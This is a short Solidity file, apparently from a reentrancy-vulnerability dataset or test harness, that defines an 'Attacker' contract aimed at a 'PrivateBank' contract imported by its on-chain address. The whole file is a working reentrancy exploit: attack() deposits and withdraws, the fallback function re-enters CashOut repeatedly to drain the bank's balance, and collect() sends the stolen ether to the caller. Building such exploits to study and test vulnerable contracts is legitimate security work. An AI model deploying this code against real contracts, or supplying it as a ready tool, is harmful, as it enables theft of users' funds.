pragma solidity ^0.4.24;
import "../dataset/reentrancy/0xb93430ce38ac4a6bb47fb1fc085ea669353fd89e.sol";

contract Attacker {
    PrivateBank public bank;
    uint public amount;

    function Attacker(address _bank) public {
        bank = PrivateBank(_bank);
    }

    function attack() public payable {
        amount = msg.value;
        bank.Deposit.value(msg.value)();
        bank.CashOut(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(bank).balance >= amount) {
            bank.CashOut(amount);
        }
    }
}
